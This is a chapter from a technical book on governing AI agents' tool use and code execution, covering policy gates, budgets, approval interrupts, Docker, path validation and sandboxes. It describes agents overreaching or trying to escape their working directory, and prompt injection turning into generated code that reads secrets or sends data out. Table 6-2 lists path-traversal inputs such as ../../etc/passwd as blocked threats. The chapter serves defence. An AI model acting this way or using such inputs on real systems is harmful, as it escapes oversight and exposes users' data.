# Secure Execution and Tool Governance

<!-- PDF_PAGE: 220 -->

# PDF p. 220

## Chapter 6. Secure Execution and Tool Governance

In Chapter 5 you learned how to make your agents more predictable and governable. But predictability doesn't automatically translate into safety at the execution level once system access or code execution is involved. Running agents that can execute tools or access files in the wild without sandboxes, execution boundaries, or governed tool usage is like free solo climbing. It's highly dangerous. Except that with agents, the ramifications rarely stop with a single actor. They can spill across your entire system. One misplaced step, one unexpected tool invocation, or one silent permission leak can propagate far beyond the original boundaries. In agentic systems, failure is rarely dramatic. It's mostly quiet. A file overwritten, a credential reused, or a tool called just outside its intended scope. By the time something looks wrong, the impact radius may already be significant. Think of your agents as capable junior engineers who never sleep. In this chapter you learn to treat them exactly that way, capable but in need of oversight and clear operational boundaries. To contain risk, you need to architect for defense. However, in this chapter you don't look into threats from the outside, and not how to safeguard your agents against prompt injection or malicious users. Instead, you'll learn how you can govern a potentially rogue agent. Not rogue in the way humans go rogue. But by improvising, overreaching or just by being 'helpful' one step past where your agents should stop. A rogue agent can be one that stays within its formal permissions, yet drifts outside its intended role. It chains tools in ways you didn't anticipate. It escalates capabilities gradually. It optimizes for completion, not restraint. You can picture your rogue agent as a corporate spy in your company. Polite, productive, always helpful. Never trips an alarm because they never

<!-- PDF_PAGE: 221 -->

# PDF p. 221

technically do anything forbidden. They 'just' copy, forward, sync, and tidy things up. That is what rogue tool use looks like in agentic systems. Therefore, governance in this context is about containment. You already know how to reject a tool call or an action with human-in-the-loop controls from 'Designing Human-in-the-Loop Workflows'. But that alone doesn't scale, and it breaks the illusion of autonomy you actually want your agents to have. This is why you need to decide where execution may happen, which tools may be touched, and with what budgets. You need to define when 'no' is the only correct response, and under which conditions an agent must stop, slow down, or ask for your approval. In this chapter you don't just learn how to sandbox your agents, but how to change the way they're allowed to talk to the world and interact with your system.

## Tool Governance: System Prompts Aren't Containment

This section requires you to think a little bit outside the box. The reason is that you'll be using the Agent2Agent (A2A) protocol, an open protocol that enables communication and interoperability between agentic systems, in a different way than intended by the creators of A2A. With A2A, your agents can:

- Discover each other's capabilities
- Negotiate interaction modalities such as text, structured forms, or media
- Securely collaborate on long-running tasks
- Interact without exposing internal state, memory, or tools

The protocol is designed with security, authentication, and observability as first-class concerns, making it a good choice for enterprise-grade deployments. In this section, you use A2A to enforce that your agents follow your rules, instead of relying on a system prompt to ask them to do so. I use A2A here because it already gives you structured artifacts, task states, and separation between reasoning and execution, so you don't have to invent a custom governance layer from scratch. Table 6-1 shows a highlevel overview of what you get by using A2A for tool governance.

<!-- PDF_PAGE: 222 -->

# PDF p. 222

The protocol is designed with security, authentication, and observability as first-class concerns, making it a good choice for enterprise-grade deployments. In this section, you use A2A to enforce that your agents follow your rules, instead of relying on a system prompt to ask them to do so. I use A2A here because it already gives you structured artifacts, task states, and separation between reasoning and execution, so you don't have to invent a custom governance layer from scratch. Table 6-1 shows a highlevel overview of what you get by using A2A for tool governance.

Table 6-1. Using Agent2Agent for tool governance

| Why A2A     | Primary capability                              | The 'corporate' benefit                                                                                                                                                                         |
|-------------|-------------------------------------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Artifacts   | Structured intent and decision exchange         | Agent intent, approvals, and decisions exist as first-class, reviewable records. This turns opaque agent behavior into defensible evidence for compliance, audits, and post- incident analysis. |
| Task states | Explicit execution and authorization boundaries | The system can distinguish active work from paused or blocked execution. This enables human approval, escalation, and governance without brittle hacks or implicit assumptions.                 |
| Separation  | Decoupled reasoning and execution channels      | Strategic reasoning and operational actions are isolated by design. A governance layer decides what signals are allowed to pass, reducing blast radius and preventing unauthorized execution.   |

<!-- PDF_PAGE: 223 -->

# PDF p. 223

Tool calls are privileged execution. MCP increases capability density and reachable surface area. Failures are seen as repeated calls, broad actions, and capability escalation, which can happen from normal planning behavior. The goal is sandboxing via budgets, allowlists, separation rules, argument gates, approvals, and machine-readable audit logs. While LangGraph produces tool requests, A2A enforces and executes them against MCP and streams every decision as standardized events and artifacts.

## PRODUCT REQUIREMENT PROMPTS

Sometimes it's practical to give coding agents more guidance than a single instruction. When an agent is expected to work inside a real codebase, follow existing conventions, and produce changes that are immediately usable, it helps to provide a structured specification. This is where a product requirement prompt (PRP) comes in. A PRP combines the intent of a product requirements document (PRD) with curated codebase intelligence and an explicit agent runbook. A PRD usually defines the purpose, features, and behavior of a product, aligning stakeholders and guiding development. Like a PRD, a PRP states the goal and why it matters. It also includes the information an AI needs to act correctly inside an existing system. This includes precise file paths, library versions, relevant code snippets, and architectural patterns to follow, as well as executable validation steps the agent can run to verify its work. A well-formed PRP should include:

- Context with precise file paths, library versions, and code snippet examples
- Patterns that reflect existing codebase conventions
- Validation through executable commands the AI can run to verify its work

This gives a coding agent everything it needs to deliver a concrete, working piece of software on the first pass.

<!-- PDF_PAGE: 224 -->

# PDF p. 224

In the remaining part of this section you'll build an A2A governor that decides whether a tool request is allowed, whether you want to pay for it, and whether it requires a human's approval. Figure 6-1 illustrates this architecture in an abstracted overview, showing how agent reasoning, governance, and privileged execution are intentionally separated and connected through explicit control points. In the remaining part of this section you'll build an A2A governor that



Figure 6-1. A governance control plane that forces all tool execution through explicit approval,

budgets, and audit gates.

The first step in building this approval gate is moving from hardcoded rules to a structured governance policy. Example 6-1 implements two core constraints:

### Visual content transcribed from the original PDF

Governance control plane: LangGraph handles the user interface, passes ToolRequest to an A2A governor, and receives the final answer. The governor produces audit log and A2A events. The governance gate routes approved work to a privileged executor or restricted work to human interruption.

[Original figure 1 from PDF p. 224 no Drive](https://drive.google.com/file/d/1fdKLKUpSfkiWFx6STjsHZ65OPgfrgIV2/view?usp=drivesdk) `Imagens/ai-agents-definitive-guide/page-0224-figure-1.png`

<!-- PDF_PAGE: 225 -->

# PDF p. 225

## DISCOVERY\_ONLY\_POLICY

Limits an agent to discovery without allowing execution

## SEPARATION\_POLICY

Enforces a hard boundary between discovery and execution by preventing both from happening in the same run

## Example 6-1. Defining the governance policy

```
@dataclass class GovernancePolicy : name: str tool_policies: List[ToolPolicy] max_total_calls_per_task: int = 20 max_parallel_calls: int = 3 max_runtime_seconds: int = 300 mcp_call_timeout_seconds: int = 20 allow_connection_creation: bool = False connection_and_execution_in_same_run: bool = False allowed_artifact_types: Set[str] = field(default_factory= lambda : { "policy_decision", "tool_call_log", "approval_log", "approval_request", "budget_stats", "result_summary" }) # rest of code omitted SEPARATION_POLICY = GovernancePolicy( name="Connection Separation", tool_policies=[ ToolPolicy(r"SERPAPI_LIST_TOOLS", ToolAccessLevel.ALLOWED, 1, "Discovery step"), ToolPolicy(r"^SEARCH$", ToolAccessLevel.ALLOWED, 1, "Execution step"), ToolPolicy(r"SERPAPI_.*", ToolAccessLevel.ALLOWED, 1, "Execution step"), ToolPolicy(r".*", ToolAccessLevel.FORBIDDEN, 0, "Block all others"), ],
```

<!-- PDF_PAGE: 226 -->

# PDF p. 226

```
max_total_calls_per_task=2, max_runtime_seconds=60, allow_connection_creation= True , connection_and_execution_in_same_run= False , )
```

- Global budgets.
- Connection management, to prevent capability escalation.
- Artifact filtering.
- Default-deny: if a tool isn't explicitly allowed by a pattern, it's blocked.
- In this mode, the agent can't discover and execute in the same turn, breaking the potential 'pivoting' pattern of rogue agents, where discovery is immediately followed by execution.

Once the policy is defined, the BudgetTracker (Example 6-2) acts as the active 'inspector.' It monitors every request against the live state of the task, ensuring that the agent doesn't overreach its temporal or resource limits.

## Example 6-2. Budget tracker

```
@dataclass class BudgetTracker : policy: GovernancePolicy start_time: datetime = field(default_factory=datetime.now) total_calls: int = 0 active_calls: int = 0 tool_call_counts: Dict[str, int] = field(default_factory=dict) did_connection_step: bool = False did_execution_step: bool = False paused_seconds: float = 0.0 paused_at: Optional[datetime] = None _lock: threading.Lock = field(default_factory=threading.Lock, init= False , repr= False ) # rest of code omitted def get_stats(self) -> Dict[str, Any]: """Get current budget statistics.""" elapsed = self._elapsed_seconds()
```

<!-- PDF_PAGE: 227 -->

# PDF p. 227

```
return { "elapsed_seconds": round(elapsed, 2), "total_calls": self.total_calls, "active_calls": self.active_calls, "remaining_calls": self.policy.max_total_calls_per_task -self.total_calls, "remaining_runtime": round(self.policy.max_runtime_seconds -elapsed, 2), "tool_calls": dict(self.tool_call_counts), "did_connection_step": self.did_connection_step, "did_execution_step": self.did_execution_step, }
```



- Connection flags track the agent's 'phase' to prevent capability escalation.
- The tracker automatically subtracts time spent waiting for human approval.
- Every request is checked against these remaining values before execution.
- Stats are streamed to the A2A artifacts, providing a live 'black box' recording of the session's resource consumption.







All logic flows into a single, high-privileged bottleneck: governed\_call . This function is the only point in the system where an MCP tool can actually be triggered. It ensures that the 'gauntlet of governance' is passed before a single byte is sent to a server. Example 6-3 shows how to implement this.

## Example 6-3. Central enforcement point

```
async def governed_call( request: ToolRequest, policy: GovernancePolicy, budget: BudgetTracker, mcp_session: MCPSessionManager, validator: ArgumentValidator, updater: Optional[TaskUpdater] =
```

```
None ) -> ToolResult:
```

<!-- PDF_PAGE: 228 -->

# PDF p. 228

```
# following code is simplified tool_name = request.tool_name.upper() tool_category = categorize_tool(tool_name) allowed, _, _ = policy.is_tool_allowed(tool_name) if not allowed: return _deny(tool_name, "Tool forbidden by policy", budget) if not _is_in_discovery_allowlist(tool_name): return _deny(tool_name, "Tool not in discovered MCP allowlist", budget) can_call, budget_reason = budget.can_call_tool(tool_name, tool_category) if not can_call: return _deny(tool_name, budget_reason, budget) valid, validation_msg = validator.validate(tool_name, request.arguments) if not valid: return _deny(tool_name, f"Invalid arguments: {validation_msg}", budget) budget.record_call_start(tool_name, tool_category) try : output_str = await _execute_tool(tool_name, request.arguments, mcp_session) return ToolResult( tool_name=tool_name, allowed= True , decision_reason="Executed successfully", output_summary=output_str, budget_stats_snapshot=budget.get_stats() ) except Exception as e: return _deny(tool_name, f"Execution error: {str(e)}", budget) finally : budget.record_call_end() Any failure in the logic results in an immediate denial. No tool is touched. The budget tracker checks the cumulative history of the run.
```

<!-- PDF_PAGE: 229 -->

# PDF p. 229

- Validates the specific parameters of the request to prevent runaway behavior like excessively large searches or bulk deletions before they hit the execution layer.
- Records the start of the call to update the active concurrency counters and phase flags, ensuring that the state is updated before the IO operation begins.

As a final layer, you'll plug in LangGraph interrupts to handle restricted tools. Example 6-4 forces a state-save and wait period, allowing a human to inspect the A2A artifacts (the decision log and budget snapshot) before authorizing the privileged action.

## Example 6-4. HITL approval via LangGraph interrupts

```
async def check_approval_node(state: AgentState) -> AgentState: request = state.get("pending_request") if not request: return {**state, "needs_approval": False } tool_name = request.tool_name.upper() tool_category = categorize_tool(tool_name) budget.did_connection_step = state.get("did_connection_step", False ) budget.did_execution_step = state.get("did_execution_step", False ) allowed, access_level, _ = policy.is_tool_allowed(request.tool_name) can_call, budget_reason = budget.can_call_tool(request.tool_name, cat) valid, validation_msg = validator.validate( request.tool_name, request.arguments) if not allowed or not can_call or not valid: return {**state, "pending_request": None , "final_answer": "Execution blocked"} if access_level != ToolAccessLevel.RESTRICTED: return {**state, "needs_approval": False }
```

<!-- PDF_PAGE: 230 -->

# PDF p. 230

```
approval_payload = { "tool_name": request.tool_name, "arguments": request.arguments, "rationale": request.rationale, "timestamp": time.time() } approved = interrupt(approval_payload) return {**state, "approval_granted": approved, "needs_approval": False }
```













- Sync current budget state with graph state.
- cat is the normalized tool category derived earlier from the tool name. In the full notebook, this is part of the policy/budget setup; here the listing focuses on the HITL approval gate.
- Before ever asking a human, the governor automatically blocks requests that violate hard constraints (policy, budget, or argument gates).
- If a tool is ALLOWED (not restricted), the node passes through without pausing.
- The data sent to the human includes the agent's rationale behind the action to enable informed decision making.
- The interrupt function pauses the graph and saves the state. When the human provides a 'resume' signal, the graph wakes up and assigns the human's choice.

The key takeaway for this section is that MCP provides capabilities to your agents, A2A helps you govern tool execution, and LangGraph interrupts together with HITL patterns help you manage the final execution logic. However, once agents can execute code, governance at the tool level is no longer sufficient. Reasoning mistakes are reversible. Execution isn't. You don't want to guess about the state of your system, so execution itself needs to live inside a sandbox.

<!-- PDF_PAGE: 231 -->

# PDF p. 231

## Sandboxing Agent Execution

Sandboxing coding agent execution isn't only about isolating code from the host operating system. You also have to decide where your code execution should happen, and under which constraints. At a high level, sandboxing mechanisms fall into three complementary categories:

## Runtime isolation

This layer isolates execution processes from the host system to limit blast radius if something goes wrong. Isolation is enforced at the operating system or hardware boundary using containers or virtual machines. The primary concern here is preventing untrusted or partially trusted code from accessing host resources, escaping its execution environment, or interfering with other workloads.

## Ephemeral execution environments

This layer focuses on lifecycle and state management rather than raw isolation strength. Execution environments are created on demand, scoped to a single task, session, or agent run, and destroyed immediately afterward. The goal is to prevent state leakage across runs, enable parallel execution, and ensure reproducibility through clean startup conditions.

## Governed execution services

In this layer, code execution is not embedded into the agent process at all. Instead, execution is externalized behind a controlled interface. Agents submit structured execution requests and receive structured results. Policies, budgets, timeouts, and approval mechanisms are enforced outside the agent, turning execution into a privileged capability rather than a direct action.

In short, runtime isolation constrains where code can run. Ephemeral environments constrain how long execution state can persist. Governed execution constrains who may execute what, when, and under which conditions. Note, these layers are cumulative, not mutually exclusive. The following sections explain these different concepts in increasing order of abstraction, starting with runtime isolation.

<!-- PDF_PAGE: 232 -->

# PDF p. 232

In short, runtime isolation constrains where code can run. Ephemeral environments constrain how long execution state can persist. Governed execution constrains who may execute what, when, and under which conditions. Note, these layers are cumulative, not mutually exclusive. The following sections explain these different concepts in increasing order of abstraction, starting with runtime isolation.

## Runtime Isolation with Docker

Docker is the most common starting point to isolate your agent's execution. It gives you a reproducible filesystem, a constrained process boundary, and a clean way to drop privileges before any code runs. That alone already

eliminates an entire class of accidental failures and 'oops, the agent touched the host' moments.

Example 6-5 implements a minimal but deliberate setup. The goal with this Dockerfile is to define explicit execution boundaries. You have a nonroot user, and make it unambiguous where agent code is allowed to read, write, and execute. This is the baseline layer you want in place before you even start thinking about higher-level governance.

## Example 6-5. Example Dockerfile

```
FROM python:3.11-slim RUN apt-get update && apt-get install -y \ gcc \ && rm -rf /var/lib/apt/lists/* RUN groupadd --system appgroup \ && useradd --system -g appgroup -d /home/appuser -m appuser RUN mkdir -p /app/work /app/runs \ && chown -R appuser:appgroup /app \ && chmod -R 755 /app/work /app/runs WORKDIR /app COPY requirements.txt /app/ RUN pip install --no-cache-dir -r requirements.txt COPY --chown=appuser:appgroup . /app/ RUN chmod +x /app/start.sh USER appuser
```

<!-- PDF_PAGE: 233 -->

# PDF p. 233

```dockerfile
ENV WORK_DIR=/app/work
ENV RUNS_DIR=/app/runs
ENV HOME=/home/appuser

EXPOSE 8501
EXPOSE 8010

CMD ["/app/start.sh"]
```

1. Install systemdependencies.
2. Create non-root user and group.
3. Create writable directories with proper permissions.
4. Set working directory.
5. Copy requirements first for better caching.
6. Copy application files with proper ownership.
7. Drop privileges.
8. Explicit execution boundaries.

I'm sure you recognize the pattern. What matters isn't the syntax, but the intent. You have a predictable startup, least-privilege by default, and no implicit access to the surrounding system. However, even inside a container, I suggest, you don't allow an agent to write to arbitrary paths. Containers reduce your blast radius, but they don't prevent directory traversal bugs or 'helpful' file writes that end up outside the intended output area. This is the same class of issue described in OWASP's Path Traversal guidance. If untrusted input can influence paths, you must assume attempts like ../../.. will happen, whether maliciously or by accident.

<!-- PDF_PAGE: 234 -->

# PDF p. 234

## DON'T UNDERESTIMATE PATH HANDLING

If this level of caution sounds paranoid, fair enough. I thought so too. Then I watched an agent with file access try to escape its working directory on my system. Thankfully, every write went through the validation logic described in this section, so the attempt failed fast and resulted in a clean error instead of a silent write somewhere it didn't belong.

To make writes unambiguous, you should define a single writable root directory and validate every path against it before touching the filesystem. Example 6-6 shows how to implement this.

```
WORK_DIR = Path(os.environ.get("WORK_DIR", str(EXAMPLE_DIR))).resolve() def work_path(*parts): """""" p = (WORK_DIR / Path(*parts)).resolve() try : p.relative_to(WORK_DIR) except ValueError : raise RuntimeError (f"Illegal write outside WORK_DIR: {p}") return p
```

Example 6-6. Function to avoid path traversal

- Create a path within WORK\_DIR with validation against directory traversal.

Table 6-2 gives you a compact overview of the threat classes this approach is designed to block. The key point is that every filesystem interaction is treated as untrusted until proven otherwise.

<!-- PDF_PAGE: 235 -->

# PDF p. 235

Table 6-2. Path protection

| Threat class        | Example                             | Outcome   |
|---------------------|-------------------------------------|-----------|
| Directory traversal | ../../etc/passwd                    | Blocked   |
| Symlink attacks     | Symlink resolving outside WORK_D IR | Blocked   |
| Absolute path abuse | /etc/shadow or /home/user           | Blocked   |
| Path manipulation   | Any attempt to escape the boundary  | Blocked   |

Figure 6-2 illustrates how this validation is applied in practice. Every path request is normalized, resolved, and checked against a single writable root before any file operation is allowed to proceed. Anything that falls outside that boundary fails fast.

<!-- PDF_PAGE: 236 -->

# PDF p. 236

Figure 6-2. Path validation flow. Fiaure 6. 2. Dath validation flew



This Docker setup works well for headless agent execution and governed workflows, for instance, if you run CLI agents. However, once you add an interactive UI, which you'd eventually want to do to give users access to your agents, this setup can start to work against you. Frameworks such as Streamlit assume a more permissive runtime: writable state, long-lived processes, and direct access to the execution environment. If you fully lock down the container, you often end up fighting the UI framework instead of your agent logic. In practice, I recommend splitting this into two layers: a tightly constrained execution layer for the agents, and a more permissive orchestration or UI layer that talks to the agent through a clean API boundary.

| ZERO-TRUST UI AS IMPLICIT FIREWALL                                                                                                                                                                                                           |
|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| This setup keeps privileged actions off the client. The browser only talks to Streamlit. FastAPI stays internal, and all API keys and outbound calls live behind that boundary. That removes direct internet exposure of your agent runtime. |

### Visual content transcribed from the original PDF

Path validation: relative paths are joined to the base. Absolute paths first require a boundary check. After resolving the path and links, an out-of-bound destination is blocked; a safe path can proceed to the file operation.

[Original figure 1 from PDF p. 236 no Drive](https://drive.google.com/file/d/1lkgAyf21Ug9d-jPwpKxJWY6hmr1dOPvl/view?usp=drivesdk) `Imagens/ai-agents-definitive-guide/page-0236-figure-1.png`

<!-- PDF_PAGE: 237 -->

# PDF p. 237

Figure 6-3 shows an example of such combination, and how the different applications are bounded.



Figure 6-3. The key security benefit is that Streamlit never touches the outside world directly. All external API calls (such as OpenRouter or Exa) go through FastAPI (Port 8010), which runs inside Docker alongside Streamlit. File paths never escape the container.

For instance, you can run the agents inside a locked-down container and expose only a small HTTP surface for starting runs, approving actions, and retrieving artifacts. In this setup, a lightweight framework such as FastAPI simply provides a minimal API boundary between a permissive UI layer and a constrained execution layer, without sharing process space, filesystem access, or runtime state. This separation keeps the agent governable while avoiding constant friction with interactive frameworks.

### Visual content transcribed from the original PDF

Deployment boundary: browser to Streamlit on port 8501 only. Streamlit reaches FastAPI over localhost:8010. Agent calls and scheduler write inside the working directory. External APIs are reached outbound only.

[Original figure 1 from PDF p. 237 no Drive](https://drive.google.com/file/d/1paqL9PvcasjINb1gaeXU76ldTHwOhLPK/view?usp=drivesdk) `Imagens/ai-agents-definitive-guide/page-0237-figure-1.png`

<!-- PDF_PAGE: 238 -->

# PDF p. 238

| ISOLATION BEYOND DOCKER                                                                                                                                                                                                                                                                                                                                                                       |
|-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Docker is a practical packaging and distribution mechanism, but it isn't a hard security boundary. If your agents execute untrusted or partially trusted code, you may want stronger isolation guarantees at the runtime level in your deployed system.                                                                                                                                       |
| Firecracker is an open source virtualization technology that is purpose- built for creating and managing secure, multitenant container- and function-based workloads. It uses lightweight microVMs to provide hardware-level isolation with fast startup times and minimal overhead. This makes it a good fit for short-lived, high-risk execution tasks such as agent-driven code execution. |
| gVisor, developed by Google, is an open source, Linux-compatible container sandbox that runs anywhere existing container tooling does. gVisor enables cloud-native container security and portability by intercepting and mediating system calls in user space.                                                                                                                               |
| Both Firecracker and gVisor integrate with Kubernetes. In practice, this allows you to run agent execution workloads on hardened nodes while still benefiting from Kubernetes scheduling, scaling, and lifecycle management. For example, you can spin up Kubernetes nodes with gVisor enabled on GCP and route only privileged or untrusted agent execution through those nodes.             |

Table 6-3 shows recommended best practices to secure your filesystem, even if you're already using Docker with least-privilege setup.

<!-- PDF_PAGE: 239 -->

# PDF p. 239

Table 6-3. Filesystem security best practices

| Practice              | Implementation                     | Protection against                                     |
|-----------------------|------------------------------------|--------------------------------------------------------|
| Single writable root  | WORK_DIR environment variable      | Accidental or malicious writes outside scope           |
| Path canonicalization | Path(...).resolve()                | Parent-directory traversal ( ../ ) and symlink escapes |
| Boundary validation   | Prefix check against WO RK_DIR     | Directory traversal                                    |
| Fail-fast enforcement | RuntimeError on violation          | Silent corruption or leakage                           |
| Explicit write intent | All writes go through w ork_path() | Ungoverned file access                                 |

Even if you apply the strict runtime isolation and filesystem governance of this section, this is still a shared execution environment. Your agent is contained, but it's contained with itself. If you execute untrusted or highvariance code, especially code synthesized at runtime, you may want one more line of defense. This is where a separate execution sandbox comes in -not as a replacement for containers or path validation, but as an additional isolation layer for the code the agent produces.

## Isolated Coding Sandboxes in the Cloud

At some point, isolating execution inside your own runtime is no longer enough. If agents are allowed to generate and execute arbitrary code, especially across different languages or dependency stacks, it can be safer to move execution entirely out of your system and into a dedicated sandboxing service.

<!-- PDF_PAGE: 240 -->

# PDF p. 240

At some point, isolating execution inside your own runtime is no longer enough. If agents are allowed to generate and execute arbitrary code, especially across different languages or dependency stacks, it can be safer to move execution entirely out of your system and into a dedicated sandboxing service.

Cloud-based coding sandboxes do exactly that. They provide short-lived, isolated execution environments that are created on demand; scoped to a single task, session, or agent run; and destroyed immediately afterward. The agent never executes code locally. Instead, it submits structured execution requests and receives structured results. This eliminates state leakage across runs, enables parallel execution, and makes the execution environment explicit rather than implicit.

One example of such an infrastructure is E2B, which offers isolated sandboxes that can be controlled through Python or JavaScript SDKs. Each sandbox is effectively a lightweight virtual machine dedicated to a single execution context. In practice, this often means one sandbox per agent run, user session, or LLM instance. An AI data analysis assistant, for example, would typically start a fresh sandbox for every user interaction.

## OTHER SANDBOX PROVIDERS

Other sandbox providers exist, including Runloop and Daytona. Choose based on isolation guarantees, lifecycle control, and how execution fits into your overall agent architecture.

Using cloud sandboxes is straightforward. For E2B, you start by creating a sandbox with sandbox = Sandbox.create() . As a next step, you typically expose the sandbox through a tool function. Example 6-7 implements such a simple tool function.

## Example 6-7. Create sandbox tool

```
@tool def e2b_code_interpreter(code: str) -> str: global _last_execution _last_execution = sandbox.run_code(code) summary = {
```

```
"stdout": _last_execution.logs.stdout, "stderr": _last_execution.logs.stderr, "error": str(_last_execution.error) if
```

<!-- PDF_PAGE: 241 -->

# PDF p. 241

```
_last_execution.error else None , } return json.dumps(summary, indent=2)
```

You can define the tool list as all\_tools = [tavily\_tool, e2b\_code\_interpreter] and use Tavily for controlled internet access. After wiring the tools, you instantiate the LangGraph agent as usual and prompt the agent to search for data and plot the results inside the sandbox. Example 6-8 shows an example prompt.

## Example 6-8. Example sandbox prompt

```
prompt = ( "Find a time series for US CPI inflation in 2025. " "Use the web search tool to find a source, then use the code interpreter " "to plot the series with labeled axes and a title. " "The final step must be a Python tool call that produces the plot." )
```

Sandboxes such as E2B support additional execution patterns, including pausing and resuming execution. Figure 6-4 illustrates the state transition from running to paused and then to killed.

<!-- PDF_PAGE: 242 -->

# PDF p. 242

Figure 6-4. Sandbox state transitions. Fiaure 6-4. Sandbox state transitions.

### Visual content transcribed from the original PDF

Sandbox.create enters Running. Pause preserves memory and files without executing code. Connect resumes from Paused. Kill releases resources and cannot be resumed.

[Original figure 1 from PDF p. 242 no Drive](https://drive.google.com/file/d/1pMVdoaK826XBfRkFA01IP1h1CBmrgDXy/view?usp=drivesdk) `Imagens/ai-agents-definitive-guide/page-0242-figure-1.png`

<!-- PDF_PAGE: 243 -->

# PDF p. 243

To create that flow for your sandbox, you can use sbx.sandbox\_id to access the ID of your created sandbox. Example 6-9 shows how to use the pause and resume functionality.

```
def pause_sandbox() -> None : sbx.beta_pause() print("Paused sandbox:", sbx.sandbox_id) def resume_sandbox() -> None : global sbx sbx = Sandbox.connect(sbx.sandbox_id, timeout=20 * 60) print("Connected sandbox:", sbx.sandbox_id)
```

Example 6-9. Pause and resume sandbox

If you're now questioning whether this sandbox setup also works if two independent coding agents are working in a MAS together, the answer is yes. You find this specific use case in ch06\_langgraph\_E2B.ipynb in the book's repository. Here, coder agent A generates synthetic data (200 rows) and fits it into a linear regression, while coder agent B fetches this artifact and plots the first 20 points and the fitted line.

Cloud sandboxes are the right tool when the code itself is the workload: arbitrary, high-variance, dependency-heavy computation, like the data generation and plotting the two coding agents just performed. But a large share of what you actually want an agent to execute isn't open-ended computation. It's orchestration: call this tool, loop over the results, filter them, call another. For that, spinning up a full external VM per run is both overkill and the wrong shape, because the code's only real job is to compose tools you already govern. In that case, you want the model to run the code in a minimal, capability-scoped interpreter embedded in the agent.

## Safeguarding Programmatic Tool Calling

Tool calling gives an agent a way to act outside the model. A tool might search a database, fetch a web page, inspect a file, call an API, or run a calculation. In the standard pattern, the model calls one tool, receives the result, reasons over that result, and then decides whether to call another tool. That pattern is easy to understand, but it becomes expensive when the workflow itself has structure. Think about an agent that needs to fetch data for ten items, score each result, filter out weak matches, and return the best three. With sequential tool calling, the model has to step through that process one call at a time. Each result is sent back into the model context, and each next action requires another model turn. Programmatic tool calling , also called code mode , changes the unit of action. Instead of asking the model to emit one tool call at a time, you ask it to write a short program that calls approved tools as functions. That program can use normal control flow, such as loops, conditionals, filtering, sorting, and aggregation. The program is then executed inside a sandboxed interpreter, and only the final result is returned to the model. If you want more information on how this works, I suggest taking a look at Anthropic's Programmatic Tool Calling and Code Execution with MCP posts, and Hugging Face's smolagents post. The underlying idea is that the model doesn't only decide which tool to call next, it writes the small piece of orchestration logic that connects the tool calls. The benefit is that structured work can stay structured. A loop can be written as a loop. A ranking step can be written as a sort. Intermediate results can stay inside the interpreter instead of being repeatedly pushed back into the model's context. If a task touches eight items with two tools each, the program may still make sixteen tool calls, but those calls happen inside one execution context. The model doesn't need to see every intermediate result, and the context doesn't grow with every step. That is why code mode can reduce both latency and token cost. Sequential tool calling pays for repeated model round trips and repeated context injection. Code mode pays once to generate the program, then executes the workflow inside the interpreter. The measurement in Example 6-12 makes this concrete: sixteen tool calls, zero model round trips. There is also a security benefit, but it's easy to overstate. Intermediate tool results that remain inside the interpreter don't reenter the model context, so they have fewer opportunities to steer the model's next reasoning step. A

<!-- PDF_PAGE: 244 -->

# PDF p. 244

Tool calling gives an agent a way to act outside the model. A tool might search a database, fetch a web page, inspect a file, call an API, or run a calculation. In the standard pattern, the model calls one tool, receives the result, reasons over that result, and then decides whether to call another tool. That pattern is easy to understand, but it becomes expensive when the workflow itself has structure. Think about an agent that needs to fetch data for ten items, score each result, filter out weak matches, and return the best three. With sequential tool calling, the model has to step through that process one call at a time. Each result is sent back into the model context, and each next action requires another model turn. Programmatic tool calling , also called code mode , changes the unit of action. Instead of asking the model to emit one tool call at a time, you ask it to write a short program that calls approved tools as functions. That program can use normal control flow, such as loops, conditionals, filtering, sorting, and aggregation. The program is then executed inside a sandboxed interpreter, and only the final result is returned to the model. If you want more information on how this works, I suggest taking a look at Anthropic's Programmatic Tool Calling and Code Execution with MCP posts, and Hugging Face's smolagents post. The underlying idea is that the model doesn't only decide which tool to call next, it writes the small piece of orchestration logic that connects the tool calls. The benefit is that structured work can stay structured. A loop can be written as a loop. A ranking step can be written as a sort. Intermediate results can stay inside the interpreter instead of being repeatedly pushed back into the model's context. If a task touches eight items with two tools each, the program may still make sixteen tool calls, but those calls happen inside one execution context. The model doesn't need to see every intermediate result, and the context doesn't grow with every step. That is why code mode can reduce both latency and token cost. Sequential tool calling pays for repeated model round trips and repeated context injection. Code mode pays once to generate the program, then executes the workflow inside the interpreter. The measurement in Example 6-12 makes this concrete: sixteen tool calls, zero model round trips. There is also a security benefit, but it's easy to overstate. Intermediate tool results that remain inside the interpreter don't reenter the model context, so they have fewer opportunities to steer the model's next reasoning step. A

<!-- PDF_PAGE: 245 -->

# PDF p. 245

poisoned result that never becomes part of the model context can't directly become the next instruction the model follows. However, this doesn't make programmatic tool calling safe by itself. It changes the risk boundary. You're no longer only deciding whether a model may call a tool. You're executing code generated at runtime by the model.

## DON'T SKIP THE SANDBOX

The efficiency win is a reason to use code mode, not a reason to skip the sandbox. Programmatic tool calling means executing model-generated code. Treat code mode as the optimization, and the sandbox as the precondition for using it safely.

The central security problem is that prompt injection can become executable behavior. A poisoned tool result, retrieved document, or web page can try to influence the code the model writes. In a sequential toolcalling setup, an injected instruction can at most push the model toward another structured tool call, which your governance layer can inspect. In code mode, the same injected instruction may be translated into Python that tries to read environment variables, open local files, or send data to an external endpoint. This is why programmatic tool calling must run in an environment that denies capabilities by default. The generated program should not automatically inherit access to the host filesystem, environment variables, network, credentials, or process state. It should only be able to call the functions you explicitly expose. In this section, you'll use Monty, a minimal Python interpreter written in Rust for running LLM-generated code. Monty starts from an empty execution environment rather than from a full host environment with dangerous features removed. Filesystem access, environment variables, and network access are blocked by default. The generated program can call the external functions you provide, and nothing else.

<!-- PDF_PAGE: 246 -->

# PDF p. 246

This makes Monty useful for lightweight code mode. The model can write orchestration logic, but the interpreter controls what that logic can actually reach. Monty also avoids the startup overhead of a container for small codemode tasks, with startup measured in microseconds rather than hundreds of milliseconds.

## MONTY IS EXPERIMENTAL

Monty is still labeled experimental, and it's being hardened in the open through public bug-bounty rounds. Because Monty runs embedded in your process, an escape would be a host compromise. Treat interpreter-level isolation as defense in depth, not as your only boundary. For genuinely untrusted code, nest it inside a stronger isolation tier, as discussed in Table 6-4.

